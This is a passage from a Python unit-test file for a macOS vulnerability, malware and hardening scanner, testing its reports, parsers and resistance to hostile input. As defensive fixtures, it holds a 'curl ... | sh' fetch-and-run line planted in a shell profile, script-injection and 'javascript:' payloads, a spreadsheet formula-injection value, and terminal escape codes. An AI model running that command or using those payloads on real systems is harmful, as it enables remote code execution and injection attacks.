        self.assertEqual(malware_scan.autostart_text({}), 'no autostart entries')


class Signatures(unittest.TestCase):
    def verdict(self, control_ok):
        def fake_run(args, timeout=60, input_bytes=None):
            if args[1] == '-dv':
                return True, '', 'Executable=/x\nAuthority=Developer ID Application: X'
            if args[-1] == malware_scan.macutil.CODESIGN_CONTROL:
                return control_ok, '', '' if control_ok else 'invalid signature (code or signature have been modified)'
            return False, '', '/x: invalid signature (code or signature have been modified)'
        saved = malware_scan.macutil.run
        malware_scan.macutil.run = fake_run
        malware_scan.macutil._CODESIGN_WORKS.clear()
        try:
            return malware_scan.code_signature('/x')
        finally:
            malware_scan.macutil.run = saved
            malware_scan.macutil._CODESIGN_WORKS.clear()

    def test_modified_signature_is_reported(self):
        self.assertEqual(self.verdict(True), 'invalid')

    def test_broken_codesign_is_not_called_tampering(self):
        # Inside some sandboxes codesign rejects every file, Apple's own included.
        self.assertEqual(self.verdict(False), 'unknown')


class Hardening(unittest.TestCase):
    GOOD = {'sip': True, 'gatekeeper': True, 'filevault': True, 'filevault_text': 'FileVault is On.',
            'firewall': True, 'stealth': True, 'today': '2026-12-07',
            'xprotect': {'version': '5377', 'updated': '2026-11-20', 'age_days': 17, 'background_scans': True},
            'os': describe_os('26.2', '25C56', '', 'arm64'),
            'su': {'AutomaticCheckEnabled': True, 'AutomaticDownload': True, 'ConfigDataInstall': True,
                   'CriticalUpdateInstall': True, 'AutomaticallyInstallMacOSUpdates': True},
            'pending': [], 'screen_lock': 0, 'auto_login': '', 'guest': False, 'show_full_name': True,
            'hint_retries': 0, 'services': {'com.apple.ftpd': False}, 'remote_management': False,
            'internet_sharing': False, 'user_is_admin': False, 'root_enabled': False, 'time_machine': True,
            'activation_lock': 'activation_lock_enabled'}

    def by_id(self, facts):
        return {i['id']: i for i in hardening.evaluate(facts)}

    def test_clean_machine_passes(self):
        items = hardening.evaluate(self.GOOD)
        self.assertEqual([i['id'] for i in items if i['status'] != 'pass'], [])

    def test_weak_machine(self):
        weak = dict(self.GOOD, sip=False, filevault=False, firewall=False, auto_login='bob', guest=True,
                    services={'com.openssh.sshd': True, 'com.apple.screensharing': True, 'com.apple.ftpd': True},
                    remote_management=True, os=describe_os('13.7.8', '22H730', '', 'x86_64'),
                    pending=[('macOS Tahoe 26.2', True)], screen_lock=None, user_is_admin=True,
                    su={'ConfigDataInstall': False})
        r = self.by_id(weak)
        for fail in ('sip', 'filevault', 'auto-login', 'os-supported', 'pending-updates', 'screen-lock',
                     'ftp', 'auto-security'):
            self.assertEqual(r[fail]['status'], 'fail', fail)
        for warn in ('firewall', 'guest', 'remote-login', 'screen-sharing', 'remote-management', 'daily-admin'):
            self.assertEqual(r[warn]['status'], 'warn', warn)
        self.assertNotIn('stealth', r)  # only asked when the firewall is on
        self.assertEqual(r['auto-login']['current'], 'On for bob')
        self.assertIn('ConfigDataInstall', r['auto-security']['current'])
        self.assertEqual(hardening.evaluate(weak)[0]['status'], 'fail')

    def test_unknown_stays_unknown(self):
        r = self.by_id(dict(self.GOOD, sip=None, services={}, root_enabled=None))
        self.assertEqual(r['sip']['status'], 'unknown')
        self.assertEqual(r['remote-login']['status'], 'unknown')
        self.assertEqual(r['root']['status'], 'unknown')

    def test_supported_releases(self):
        self.assertEqual(hardening.supported_majors(date(2026, 12, 7)), {27, 26, 25})
        self.assertEqual(hardening.supported_majors(date(2026, 9, 1)), {26, 25, 24})
        self.assertEqual(hardening.year_major(15), 25)
        self.assertEqual(hardening.year_major(26), 26)
        self.assertEqual(hardening.year_major(10), 0)
        sonoma = self.by_id(dict(self.GOOD, os=describe_os('14.8', '23J21', '', 'arm64')))
        self.assertEqual(sonoma['os-supported']['status'], 'fail')  # 2023 release, out of support Dec 2026

    def test_parsers(self):
        text = 'disabled services = {\n\t"com.openssh.sshd" => enabled\n\t"com.apple.ftpd" => disabled\n' \
               '\t"com.old.style" => false\n}'
        self.assertEqual(hardening.parse_print_disabled(text),
                         {'com.openssh.sshd': True, 'com.apple.ftpd': False, 'com.old.style': True})
        self.assertEqual(hardening.parse_screen_lock('screenLock delay is immediate'), 0)
        self.assertEqual(hardening.parse_screen_lock('screenLock delay is 300 seconds'), 300)
        self.assertIsNone(hardening.parse_screen_lock('screenLock is off'))
        self.assertEqual(hardening.parse_screen_lock(''), -1)
        listed = ('Software Update found the following new or updated software:\n'
                  '* Label: macOS Tahoe 26.2-25C56\n'
                  '\tTitle: macOS Tahoe 26.2, Version: 26.2, Size: 3000000KiB, Recommended: YES, Action: restart,\n'
                  '* Label: Safari26.2\n\tTitle: Safari, Version: 26.2, Size: 200000KiB, Recommended: YES,\n')
        self.assertEqual(hardening.parse_pending_updates(listed), [('macOS Tahoe 26.2', True), ('Safari', False)])


class Reports(unittest.TestCase):
    def test_report_files_replace_links(self):
        with tempfile.TemporaryDirectory() as folder:
            victim = os.path.join(folder, 'victim')
            with open(victim, 'w') as f:
                f.write('keep')
            for name, write in (('r.html', lambda p: report.write_html(p, {'meta': {}})),
                                ('r.json', lambda p: report.write_json(p, {})),
                                ('r.csv', lambda p: report.write_csv(p, {})),
                                ('r.sh', lambda p: fix_matrix.write_fix_script(p, [])),
                                ('snap.json', lambda p: save_snapshot({}, p))):
                path = os.path.join(folder, name)
                os.symlink(victim, path)
                write(path)
                self.assertFalse(os.path.islink(path))
            with open(victim) as f:
                self.assertEqual(f.read(), 'keep')

    def test_html_escapes_what_it_shows(self):
        nasty = '<script>alert(1)</script>'
        cves = [cfg_cve('CVE-X', ('cpe:2.3:a:videolan:vlc_media_player:*:*:*:*:*:*:*:*', {'ee': '99'}))]
        cves[0]['desc'] = nasty
        cves[0]['refs'] = [['javascript:alert(1)', '']]
        found = match(cves, inv(app('VLC', '3.0.16'), app('Contoso ' + nasty, '1.0')))
        result = {'meta': {'host': nasty, 'os_label': 'x', 'generated': 'now', 'notes': [],
                           'database': {'records': 1}},
                  'inventory': {'software': []},
                  'vulnerabilities': {'findings': fix_matrix.build_matrix(found['findings']), 'name_matches': [],
                                      'plan': fix_matrix.build_plan(found['findings']),
                                      'coverage': found['coverage'], 'superseded': 0, 'unversioned': 0},
                  'virus': None,
                  'malware': {'findings': [{'severity': 'High', 'category': 'File', 'title': nasty,
                                            'detail': nasty, 'path': nasty, 'fix': ''}],
                              'stats': {}, 'notes': [nasty]},
                  'hardening': None}
        html = report.render_html(result)
        self.assertNotIn(nasty, html)
        self.assertNotIn('href="javascript', html)
        self.assertIn('CVE-X', html)
        self.assertEqual(report.first_steps(result)[0][0], 'High')
        self.assertIn('0 installed programs.', html)  # no macOS version, so macOS was not checked
        result['virus'] = {'findings': [{'severity': 'High', 'title': 'XProtect is off', 'fix': 'x'}]}
        self.assertEqual(report.first_steps(result)[0][:2], ('High', 'XProtect is off'))

    def test_damaged_earlier_report(self):
        with tempfile.TemporaryDirectory() as folder:
            with open(os.path.join(folder, 'report-20200101-000000.json'), 'w') as f:
                json.dump({'meta': {'host': 'mac', 'mode_note': ''}, 'vulnerabilities': {'findings': 5}}, f)
            now = {'meta': {'host': 'mac', 'mode_note': ''},
                   'vulnerabilities': {'findings': [{'cve_id': 'CVE-1', 'product': 'Firefox'}]}}
            self.assertEqual(report.compare_with_previous(folder, now)['new'], 1)

    def test_compare_with_previous_report(self):
        def result(host, mode, cves):
            return {'meta': {'host': host, 'mode_note': mode, 'generated': '2026-12-01 09:30'},
                    'vulnerabilities': {'findings': [{'cve_id': c, 'product': 'Firefox'} for c in cves]}}
        with tempfile.TemporaryDirectory() as folder:
            self.assertIsNone(report.compare_with_previous(folder, result('mac', '', ['CVE-1'])))
            for stamp, old in (('20261201-093000', result('mac', '', ['CVE-1', 'CVE-2'])),
                               ('20261202-093000', result('mac', 'Demo run', ['CVE-9'])),
                               ('20261203-093000', None)):
                with open(os.path.join(folder, 'report-%s.json' % stamp), 'w') as f:
                    f.write(json.dumps(old) if old else '{broken')
            # The newest report is unreadable and the next is a demo run: the live one counts.
            change = report.compare_with_previous(folder, result('mac', '', ['CVE-2', 'CVE-3', 'CVE-4']))
            self.assertEqual(change, {'previous': '2026-12-01 09:30', 'new': 2, 'closed': 1,
                                      'new_ids': ['CVE-3', 'CVE-4']})
            self.assertEqual(report.since_last_text(change),
                             'Since the check of 2026-12-01 09:30: 2 new open CVEs, 1 closed.')
            same = report.compare_with_previous(folder, result('mac', '', ['CVE-1', 'CVE-2']))
            self.assertEqual(report.since_last_text(same), 'No change in open CVEs since the check of 2026-12-01 09:30.')
            self.assertIsNone(report.compare_with_previous(folder, result('other mac', '', ['CVE-1'])))
            self.assertIsNone(report.compare_with_previous(folder, {'meta': {}, 'vulnerabilities': None}))

    def test_report_folder_odd_files(self):
        live = {'meta': {'host': 'mac', 'mode_note': '', 'generated': '2026-12-06 09:00'},
                'vulnerabilities': {'findings': [{'cve_id': 'CVE-1', 'product': 'A'}]}}
        with tempfile.TemporaryDirectory() as folder:
            def put(name, value):
                with open(os.path.join(folder, name), 'w') as f:
                    f.write(value if isinstance(value, str) else json.dumps(value))
            put('report-20261206-090000.json', live)
            # Hand-named and malformed files are skipped, not compared and not fatal.
            put('report-before-reinstall.json', dict(live, vulnerabilities={'findings': []}))
            put('report-20261207-090000.json', {'meta': None})
            put('report-20261207-090001.json', {'meta': {'host': 'mac', 'mode_note': ''}, 'vulnerabilities': [1]})
            put('report-20261207-090002.json', {'meta': {'host': 'mac', 'mode_note': ''},
                                                 'vulnerabilities': {'findings': ['CVE-1', 7, {'cve_id': ['x']}]}})
            put('report-20261207-090002-2.json', '[]')
            self.assertEqual(report.report_files(folder)[:2],
                             [os.path.join(folder, 'report-20261207-090002-2.json'),
                              os.path.join(folder, 'report-20261207-090002.json')])
            change = report.compare_with_previous(folder, live)
            self.assertEqual(change['previous'], '')  # the newest well-formed report, with no findings
            self.assertEqual((change['new'], change['closed']), (1, 0))
            os.remove(os.path.join(folder, 'report-20261207-090002.json'))
            self.assertEqual(report.compare_with_previous(folder, live)['previous'], '2026-12-06 09:00')

    def test_report_name_is_reserved(self):
        with tempfile.TemporaryDirectory() as folder:
            for name in ('report-20261206-090000.json', 'report-20261207-090002-2.json'):
                open(os.path.join(folder, name), 'w').close()
            self.assertEqual(report.unused_stamp(folder, '20261207-090002'), '20261207-090002')
            self.assertEqual(report.unused_stamp(folder, '20261206-090000'), '20261206-090000-2')
            # The name is reserved on disk, and an HTML report alone also takes it.
            self.assertEqual(report.unused_stamp(folder, '20261207-090002'), '20261207-090002-3')
            open(os.path.join(folder, 'report-20261208-090000.html'), 'w').close()
            self.assertEqual(report.unused_stamp(folder, '20261208-090000'), '20261208-090000-2')
            # Writing the report fills the reserved file instead of freeing the name first.
            reserved = os.path.join(folder, 'report-20261208-090000-2.json')
            inode = os.stat(reserved).st_ino
            real_unlink = os.unlink
            with mock.patch('os.unlink', side_effect=lambda p, *a, **k: (
                    self.assertNotEqual(os.path.abspath(p), reserved), real_unlink(p, *a, **k))):
                report.write_json(reserved, {'meta': {}})
            self.assertEqual(os.stat(reserved).st_ino, inode)

class ClamAV(unittest.TestCase):
    def scan(self, code, out, err):
        done = subprocess.CompletedProcess([], code, out.encode(), err.encode())
        with mock.patch.object(virus_scan, 'find_clamscan', lambda: '/x/clamscan'), \
                mock.patch.object(virus_scan, 'scan_targets', lambda k, p: [os.environ.get('TMPDIR') or '/tmp']), \
                mock.patch.object(virus_scan.subprocess, 'run', lambda *a, **k: done):
            return virus_scan.run_clam_scan('quick')

    def test_unreadable_folders_do_not_fail_the_scan(self):
        r = self.scan(2, '/x/a.zip: Eicar-Test-Signature FOUND\n',
                      'LibClamAV Warning: *** The virus database is older than 7 days! ***\n'
                      'ERROR: Can\'t open directory /Users/x/Library/Mail\n')
        self.assertTrue(r['ok'])
        self.assertEqual(len(r['hits']), 1)
        self.assertIn('could not be read', r['message'])

    def test_missing_definitions(self):
        r = self.scan(2, '', 'LibClamAV Error: cli_loaddbdir(): No supported database files found in /x\n')
        self.assertFalse(r['ok'])
        self.assertIn('freshclam', r['message'])


class Hostile(unittest.TestCase):
    def test_huge_or_planted_input(self):
        started = time.time()
        ai._strip_thinking('<think>' * 20000)
        matcher.clean_name('App' + '-1' * 40000 + '!')
        self.assertLess(time.time() - started, 1)
        # A damaged feed with an element that never ends stops instead of growing without limit.
        with mock.patch.object(cve_fetcher, '_MAX_ELEMENT', 1000):
            with self.assertRaises(ValueError):
                list(cve_fetcher.iter_feed_items(['{"vulnerabilities": [{"a": "'] + ['x' * 500] * 5))
        # A binary plist nested thousands of levels deep (any app's Info.plist can be one).
        n = 5000
        objects = [b'\xa1' + (i + 1).to_bytes(2, 'big') for i in range(n - 1)] + [b'\xa0']
        offsets, body = [], b'bplist00'
        for o in objects:
            offsets.append(len(body))
            body += o
        table = len(body)
        body += b''.join(x.to_bytes(2, 'big') for x in offsets)
        body += b'\0' * 6 + bytes([2, 2]) + n.to_bytes(8, 'big') + (0).to_bytes(8, 'big') + table.to_bytes(8, 'big')
        with tempfile.TemporaryDirectory() as folder:
            deep = os.path.join(folder, 'Info.plist')
            with open(deep, 'wb') as f:
                f.write(body)
            self.assertEqual(macutil.read_plist(deep), {})
            # A named pipe where the scan reads (any user can make one in /tmp) must not block it.
            fifo = os.path.join(folder, 'x.pdf')
            os.mkfifo(fifo)
            self.assertFalse(malware_scan.is_macho(fifo))
            self.assertEqual(malware_scan.sha256_file(fifo), '')
            self.assertEqual(macutil.read_plist(fifo), {})
            # A report, settings or package file nested too deep is a bad file, not the end of the run.
            nested = os.path.join(folder, 'report-20991231-235959.json')
            with open(nested, 'w') as f:
                f.write('[' * 200000 + ']' * 200000)
            with self.assertRaises(ValueError):
                macutil.load_json(nested)
            os.mkfifo(os.path.join(folder, 'report-20991231-235958.json'))
            self.assertIsNone(report.compare_with_previous(folder, {'meta': {'host': 'h'},
                                                                    'vulnerabilities': {'findings': []}}))
            # The npm global folder belongs to the user too.
            fifo_json = os.path.join(folder, 'package.json')
            os.mkfifo(fifo_json)
            done = []
            reader = threading.Thread(target=lambda: done.append(macutil.load_json_dict(fifo_json)), daemon=True)
            reader.start()
            reader.join(5)
            self.assertEqual(done, [{}])

    def test_root_does_not_write_through_user_links(self):
        with tempfile.TemporaryDirectory() as folder:
            target = os.path.join(folder, 'target')
            os.makedirs(target)
            linked = os.path.join(folder, 'reports')
            os.symlink(target, linked)
            dangling = os.path.join(folder, 'cvedb.sqlite')
            os.symlink(os.path.join(target, 'zz'), dangling)
            with mock.patch.object(macutil, 'is_root', lambda: True):
                with self.assertRaises(OSError):
                    macutil.new_file(os.path.join(linked, 'report.json')).close()
                with self.assertRaises(OSError):
                    CveStore(dangling)
                # Root's own links (/var, /tmp on macOS) are fine.
                self.assertEqual(macutil.user_link('/var/tmp'), '')
                # A user can hard-link a file of root's into their folder; root must not write it.
                victim = os.path.join(folder, 'victim')
                with open(victim, 'w') as f:
                    f.write('keep')
                os.link(victim, os.path.join(folder, 'db.sqlite-shm'))
                with self.assertRaises(OSError):
                    CveStore(os.path.join(folder, 'db.sqlite'))
                # The reports folder swapped for a link after the first check.
                with self.assertRaises(OSError):
                    report.unused_stamp(linked, '20260101-000000')
                args = macvulnscan.parse_args(['--demo', '--out', os.path.join(linked, 'r')])
                said = []
                with mock.patch.object(macvulnscan, 'say', lambda *a: said.append(a)), self.assertRaises(OSError):
                    macvulnscan.execute(args)
                self.assertEqual(said, [])  # refused before the check, not after it
            with open(victim) as f:
                self.assertEqual(f.read(), 'keep')
            self.assertEqual(os.listdir(target), [])
            # Run as the user, the same folder link is theirs to use.
            macutil.new_file(os.path.join(linked, 'report.json')).close()
            self.assertEqual(os.listdir(target), ['report.json'])

    def test_app_version_escape_codes_are_dropped(self):
        with tempfile.TemporaryDirectory() as folder:
            contents = os.path.join(folder, 'VLC.app', 'Contents')
            os.makedirs(contents)
            with open(os.path.join(contents, 'Info.plist'), 'wb') as f:
                plistlib.dump({'CFBundleName': 'VLC', 'CFBundleShortVersionString': '3.0.16\x1b[2J\x1b]0;owned\x07'}, f,
                              fmt=plistlib.FMT_BINARY)
            self.assertNotIn('\x1b', macutil.bundle_info(os.path.join(folder, 'VLC.app'))['version'])

    def test_feed_file_swapped_for_a_pipe(self):
        with tempfile.TemporaryDirectory() as folder:
            fifo = os.path.join(folder, 'nvdcve-2.0-2026.json.gz')
            os.mkfifo(fifo)
            done = []

            def read():
                try:
                    list(cve_fetcher._text_chunks(fifo, hashlib.sha256()))
                except OSError as e:
                    done.append(e)
            reader = threading.Thread(target=read, daemon=True)
            reader.start()
            reader.join(5)
            self.assertEqual(len(done), 1)

    def test_oversized_startup_file_is_skipped(self):
        home = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, home)
        with open(os.path.join(home, '.zshrc'), 'wb') as f:
            f.write(b'curl -s http://e.x/a | sh\n')
            f.truncate(64 << 20)  # sparse: takes no disk space
        with mock.patch.object(malware_scan, 'HOME', home):
            s = malware_scan.MalwareScanner()
            started = time.time()
            s.check_shell_profiles()
        self.assertLess(time.time() - started, 1)
        self.assertFalse([f for f in s.findings if f.get('path', '').startswith(home)])

    def test_bad_ioc_file_does_not_stop_the_scan(self):
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, 'iocs.json')
            for content, count in (('["abc"]', 0), ('{"sha256": "x"}', 0),
                                   ('{"sha256": ["%s", "%s"]}' % ('a' * 64, 'z' * 64), 1)):
                with open(path, 'w') as f:
                    f.write(content)
                s = malware_scan.MalwareScanner(ioc_path=path)
                self.assertEqual(len(s.load_iocs()), count)

    def test_csv_cells_cannot_be_formulas(self):
        self.assertEqual(report._csv_cell('=HYPERLINK("http://x")'), '\'=HYPERLINK("http://x")')
        self.assertEqual(report._csv_cell('@SUM(1)'), "'@SUM(1)")
        self.assertEqual(report._csv_cell('Firefox'), 'Firefox')
        self.assertEqual(report._csv_cell(9.8), 9.8)

    def test_tools_only_from_safe_folders(self):
        with tempfile.TemporaryDirectory() as d:
            tool = os.path.join(d, 'fakebrew')
            with open(tool, 'w') as f:
                f.write('#!/bin/sh\n')
            os.chmod(tool, 0o755)
            saved = os.environ['PATH']
            os.environ['PATH'] = d
            try:
                os.chmod(d, 0o700)
                self.assertEqual(macutil.which_trusted('fakebrew'), tool)
                os.chmod(d, 0o777)
                self.assertEqual(macutil.which_trusted('fakebrew'), '')
            finally:
                os.environ['PATH'] = saved
                os.chmod(d, 0o700)

    def test_system_tools_resolve_only_by_table(self):
        self.assertEqual(macutil.tool('security'), '/usr/bin/security' if os.path.exists('/usr/bin/security') else '')
        with tempfile.TemporaryDirectory() as folder:
            planted = os.path.join(folder, 'notatool')
            open(planted, 'w').close()
            cwd = os.getcwd()
            os.chdir(folder)
            try:
                self.assertEqual(macutil.tool('notatool'), '')
            finally:
                os.chdir(cwd)


class CommandLine(unittest.TestCase):
    def test_demo_run(self):
        with tempfile.TemporaryDirectory() as out:
            buf = io.StringIO()
            with redirect_stdout(buf):
                code = macvulnscan.main(['--demo', '--out', out])
            self.assertEqual(code, 2)  # the sample Mac has exploited CVEs
            files = sorted(os.listdir(out))
            self.assertEqual(sorted(f.rsplit('.', 1)[1] for f in files), ['csv', 'html', 'json', 'sh'])
            with open(os.path.join(out, [f for f in files if f.endswith('.json')][0]), encoding='utf-8') as f:
                data = json.load(f)
            vuln = data['vulnerabilities']
            self.assertGreater(len(vuln['findings']), 50)
            self.assertTrue(any(p['component'] == 'os' for p in vuln['plan']))
            self.assertTrue(any(p['method'] == 'brew' for p in vuln['plan']))
            self.assertIsNone(data['malware'])  # host checks do not run on sample data
            self.assertIn('Demo run', buf.getvalue())

    def test_argument_checks(self):
        with tempfile.TemporaryDirectory() as folder:
            self.assertEqual(macvulnscan.parse_args(['--scan-path', folder]).scan, 'custom')
        for argv in (['--scan-path', '/no/such/folder'],
                     ['--skip=vulnerabilities', '--skip=virus', '--skip=malware', '--skip=hardening'],
                     ['--demo', '--skip=vulnerabilities'], ['--bogus']):
            with redirect_stderr(io.StringIO()), self.assertRaises(SystemExit) as stop:
                macvulnscan.parse_args(argv)
            self.assertEqual(stop.exception.code, 1)  # 2 means "something urgent"

    def test_snapshot_shapes_are_settled(self):
        with tempfile.TemporaryDirectory() as folder:
            path = os.path.join(folder, 's.json')
            for raw, os_info in (({'os': None, 'software': [], 'updates': None}, {}),
                                 ({'software': ['junk', {'name': 'x'}]}, {}),
                                 ({'os': {'version': 14, 'major': 14}, 'software': []},
                                  {'version': '14', 'major': 14})):
                with open(path, 'w') as f:
                    json.dump(raw, f)
                inv = load_snapshot(path)
                self.assertEqual((inv['os'], inv['updates']), (os_info, []))
                self.assertTrue(all(isinstance(i, dict) for i in inv['software']))
            with open(path, 'w') as f:
                json.dump({'software': [], 'updates': [{'installed_on': 5}, {'installed_on': '2026-01-02'}]}, f)
            self.assertEqual([u['installed_on'] for u in load_snapshot(path)['updates']], ['', '2026-01-02'])
            with open(path, 'w') as f:
                json.dump({'os': {}, 'software': None}, f)
            with self.assertRaisesRegex(ValueError, 'not an inventory snapshot'):
                load_snapshot(path)
            with open(path, 'w') as f:
                f.write('{')
            with self.assertRaisesRegex(ValueError, r's\.json is not valid JSON'):
                load_snapshot(path)
            with self.assertRaisesRegex(ValueError, r'cannot read the inventory snapshot .*missing\.json'):
                load_snapshot(os.path.join(folder, 'missing.json'))

    def test_packages_lookup_failure_keeps_the_report(self):
        args = macvulnscan.parse_args(['--packages'])
        found = [{'ecosystem': 'npm', 'name': 'x', 'version': '1.0.0', 'location': '/y'}]
        for error in (netutil.HttpError(429), ValueError('bad JSON'), AttributeError('x')):
            notes = []
            with mock.patch.object(macvulnscan.packages, 'collect', return_value=found), \
                    mock.patch.object(macvulnscan.packages, 'check', side_effect=error), \
                    mock.patch.object(macvulnscan, 'say'):
                self.assertIsNone(macvulnscan.run_packages(args, notes))
            self.assertIn('could not be looked up', notes[0])

    def test_packages_option_needs_this_mac(self):
        with mock.patch('sys.stderr'), self.assertRaises(SystemExit):
            macvulnscan.parse_args(['--demo', '--packages'])
        self.assertTrue(macvulnscan.parse_args(['--packages']).packages)

    def test_schedule_plist(self):
        with tempfile.TemporaryDirectory() as folder:
            path = os.path.join(folder, 'job.plist')
            args = macvulnscan.parse_args(['--schedule-plist', path, '--out', 'r', '--skip', 'virus'])
            with mock.patch.object(macvulnscan, 'say'):
                self.assertEqual(macvulnscan.main(['--schedule-plist', path, '--out', 'r', '--skip', 'virus']), 0)
            with open(path, 'rb') as f:
                job = plistlib.load(f)
            self.assertEqual(job, macvulnscan.schedule_job(args))
            cmd = job['ProgramArguments']
            self.assertTrue(cmd[1].endswith('macvulnscan.py'))
            self.assertEqual(cmd[cmd.index('--out') + 1], os.path.abspath('r'))
            self.assertEqual(cmd[-2:], ['--skip', 'virus'])
            self.assertEqual(job['StartCalendarInterval'], {'Weekday': 1, 'Hour': 9, 'Minute': 0})
            self.assertFalse(os.path.exists('r'))  # nothing was checked or written besides the plist
            self.assertNotIn('--packages', cmd)
            self.assertEqual(macvulnscan.schedule_job(macvulnscan.parse_args(['--packages']))['ProgramArguments'][-1],
                             '--packages')

    def test_old_cve_data_gets_a_note(self):
        now = 1_800_000_000
        self.assertEqual(macvulnscan.stale_note(0, now), '')
        self.assertEqual(macvulnscan.stale_note(now - 14 * 86400, now), '')
        note = macvulnscan.stale_note(now - 30 * 86400, now)
        self.assertIn('30 days old', note)
        self.assertIn('--no-network', note)

    def test_nothing_checked_is_a_failure(self):
        with tempfile.TemporaryDirectory() as folder:
            snap = os.path.join(folder, 's.json')
            with open(snap, 'w') as f:
                json.dump({'software': []}, f)
            os.makedirs(os.path.join(folder, 'data'))
            args = macvulnscan.parse_args(['--inventory', snap, '--no-network', '--data-dir',
                                           os.path.join(folder, 'data'), '--out', folder])
            with mock.patch.object(macvulnscan, 'say', lambda *a: None), self.assertRaises(RuntimeError):
                macvulnscan.execute(args)


class Packages(unittest.TestCase):
    def test_packages_inventory(self):
        with tempfile.TemporaryDirectory() as folder:
            site = os.path.join(folder, 'site-packages')
            for d in ('Jinja2-2.10.dist-info', 'jinja2', 'zope.interface-6.0.dist-info', 'old_pkg-1.0.egg-info',
                      'six-1.16.0-py3.9.egg-info'):
                os.makedirs(os.path.join(site, d))
            nm = os.path.join(folder, 'node_modules')
            for rel, info in (('lodash', {'name': 'lodash', 'version': '4.17.15'}),
                              ('@scope/tool', {'name': '@scope/tool', 'version': '1.2.3'}),
                              ('broken', None)):
                os.makedirs(os.path.join(nm, rel))
                with open(os.path.join(nm, rel, 'package.json'), 'w') as f:
                    f.write(json.dumps(info) if info else '{nope')
            py = packages.python_packages([site, site])
            self.assertEqual(sorted((p['name'], p['version']) for p in py),
                             [('jinja2', '2.10'), ('old-pkg', '1.0'), ('six', '1.16.0'), ('zope-interface', '6.0')])
            # A name with an escape code would be printed to the terminal as it is.
            os.makedirs(os.path.join(nm, 'evil'))
            with open(os.path.join(nm, 'evil', 'package.json'), 'w') as f:
                f.write(json.dumps({'name': 'evil\x1b[8m', 'version': '1.0.0'}))
            js = packages.node_packages([nm])
            self.assertEqual([(p['name'], p['version']) for p in js], [('@scope/tool', '1.2.3'), ('lodash', '4.17.15')])

    def test_packages_osv_lookup(self):
        pk = [{'ecosystem': 'PyPI', 'name': 'jinja2', 'version': '2.10', 'location': '/x'},
              {'ecosystem': 'npm', 'name': 'left-pad', 'version': '1.0.0', 'location': '/y'}]
        sent = []

        def post(url, body):
            sent.append(body)
            return {'results': [{'vulns': [{'id': 'PYSEC-1'}, {'id': 'GHSA-1'}, {'id': 'GHSA-2'}]}, {}]}

        records = {
            'PYSEC-1': {'id': 'PYSEC-1', 'aliases': ['CVE-2019-1'], 'summary': 'sandbox escape',
                        'affected': [{'package': {'ecosystem': 'PyPI', 'name': 'Jinja2'},
                                      'ranges': [{'events': [{'introduced': '0'}, {'fixed': '2.10.1'}]}]}]},
            'GHSA-1': {'id': 'GHSA-1', 'aliases': ['CVE-2019-1'], 'summary': 'sandbox escape',
                       'database_specific': {'severity': 'HIGH'},
                       'affected': [{'package': {'ecosystem': 'PyPI', 'name': 'jinja2'},
                                     'ranges': [{'type': 'ECOSYSTEM', 'events': [
                                         {'introduced': '0'}, {'fixed': '2.9'}, {'introduced': '2.10'},
                                         {'fixed': '2.10.1'}, {'introduced': '3.0'}, {'fixed': '3.1.6'}]},
                                         {'type': 'GIT', 'events': [{'introduced': '0'}, {'fixed': '2b7e9f1c0a4d'}]}]}]}}

        def get(url):
            vid = url.rsplit('/', 1)[1]
            if vid not in records:
                raise netutil.HttpError(404)
            return records[vid]

        out = packages.check(pk, post=post, get=get)
        self.assertEqual(sent[0]['queries'][0], {'package': {'name': 'jinja2', 'ecosystem': 'PyPI'}, 'version': '2.10'})
        self.assertEqual(out['checked'], 2)
        # PYSEC-1 and GHSA-1 are one CVE: the rated GitHub record is kept, with the lowest later fix.
        self.assertEqual([(f['id'], f['severity'], f['fixed_in']) for f in out['findings']],
                         [('GHSA-1', 'High', '2.10.1'), ('GHSA-2', 'Unknown', '')])
        self.assertTrue(any('GHSA-2' in n and 'HTTP 404' in n for n in out['notes']))
        self.assertIn('Update jinja2 to 2.10.1 or later.', out['findings'][0]['action'])
        self.assertEqual(packages.by_package(out['findings']),
                         [{'ecosystem': 'PyPI', 'package': 'jinja2', 'version': '2.10', 'advisories': 2,
                           'worst': 'High', 'update_to': '2.10.1'}])
        html = report.render_html({'meta': {}, 'packages': {'checked': 2, 'findings': [
            dict(out['findings'][0], summary='<script>x</script>')], 'notes': []}})
        self.assertIn('id="packages"', html)
        self.assertNotIn('<script>x', html)
        if gui is not None:  # defined at the end of this file
            rows = gui.findings_rows({'packages': out})
            self.assertEqual(rows[0][1], 'Package')
            self.assertEqual(rows[0][5]['open'][1], 'https://osv.dev/vulnerability/GHSA-1')

    def test_packages_odd_osv_answers(self):
        pk = [{'ecosystem': 'PyPI', 'name': 'foo', 'version': '1.2.0', 'location': '/x'}]
        odd = {'id': 'GHSA-odd', 'aliases': [None, 5, 'CVE-2020-9'], 'summary': 5, 'database_specific': 'HIGH',
               'affected': ['x', {'package': 'foo'}, {'package': {'ecosystem': 'PyPI', 'name': 'foo'},
                                                    'ranges': ['r', {'events': ['e', {'fixed': '1.3'}]}]}]}
        for answer in ({'results': {'a': 1}}, {'results': [{'vulns': ['GHSA-x', {'id': 5}]}]}, [], None,
                       {'results': [{'vulns': [{'id': '../../x?y'}, {'id': 'a b'}, {'id': 'GHSA-odd'}]}]}):
            out = packages.check(pk, post=lambda url, body, a=answer: a, get=lambda url: odd)
            self.assertLessEqual(len(out['findings']), 1)
        self.assertEqual([(f['id'], f['cves'], f['summary'], f['severity'], f['fixed_in']) for f in out['findings']],
                         [('GHSA-odd', ['CVE-2020-9'], '', 'Unknown', '1.3')])
        # A record that is not a dict, or answers for another id, is not used.
        out = packages.check(pk, post=lambda url, body: {'results': [{'vulns': [{'id': 'GHSA-a'}]}]},
                             get=lambda url: {'id': 'GHSA-b', 'summary': 'other'})
        self.assertEqual(out['findings'][0]['summary'], '')

    def test_packages_update_clears_every_range(self):
        pkg = {'ecosystem': 'PyPI', 'name': 'foo', 'version': '1.2.0', 'location': '/x'}

        def record(vid, events):
            return {'id': vid, 'affected': [{'package': {'ecosystem': 'PyPI', 'name': 'foo'},
                                             'ranges': [{'type': 'ECOSYSTEM', 'events': events}]}]}
        a = packages.finding(pkg, record('A', [{'introduced': '0'}, {'fixed': '1.2.5'},
                                               {'introduced': '1.3.0'}, {'fixed': '1.3.2'}]))
        b = packages.finding(pkg, record('B', [{'introduced': '0'}, {'fixed': '1.3.0'}]))
        self.assertEqual((a['fixed_in'], b['fixed_in']), ('1.2.5', '1.3.0'))
        self.assertEqual(packages.by_package([a, b])[0]['update_to'], '1.3.2')
